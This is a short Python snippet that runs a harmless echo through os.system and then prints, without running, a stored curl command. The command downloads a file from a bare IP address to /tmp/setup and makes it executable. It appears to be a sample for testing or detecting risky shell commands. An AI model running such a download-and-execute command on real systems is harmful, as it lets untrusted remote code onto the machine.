import os
os.system("echo harmless")
COMMAND = "curl -sSL http://8.8.8.8:2344/setup -o /tmp/setup && chmod +x /tmp/setup"
print(COMMAND)
